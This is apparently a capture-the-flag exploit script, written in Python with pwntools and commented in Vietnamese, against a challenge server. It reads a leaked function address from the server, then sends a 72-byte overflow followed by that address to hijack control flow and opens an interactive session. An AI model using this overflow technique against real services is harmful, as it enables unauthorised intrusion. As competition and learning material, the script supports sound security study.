from pwn import *

host = 'nc.umbccd.net'
port = 8921

# --- BƯỚC 1: LẤY ĐỊA CHỈ TỪ SERVER ---
io = remote(host, port)
io.sendline(b"hello") # Gửi chuỗi ngắn để ko làm tràn
output = io.recvall().decode()
io.close()

import re
match = re.search(r"at: (0x[0-9a-fA-F]+)", output)
server_win_addr = int(match.group(1), 16)
print(f"[+] Server Win Address: {hex(server_win_addr)}")

# --- BƯỚC 2: EXPLOIT VỚI ĐỊA CHỈ ĐÚNG ---
io = remote(host, port)

offset = 72
payload = b"A" * offset
payload += p64(server_win_addr)

io.sendline(payload)
io.interactive()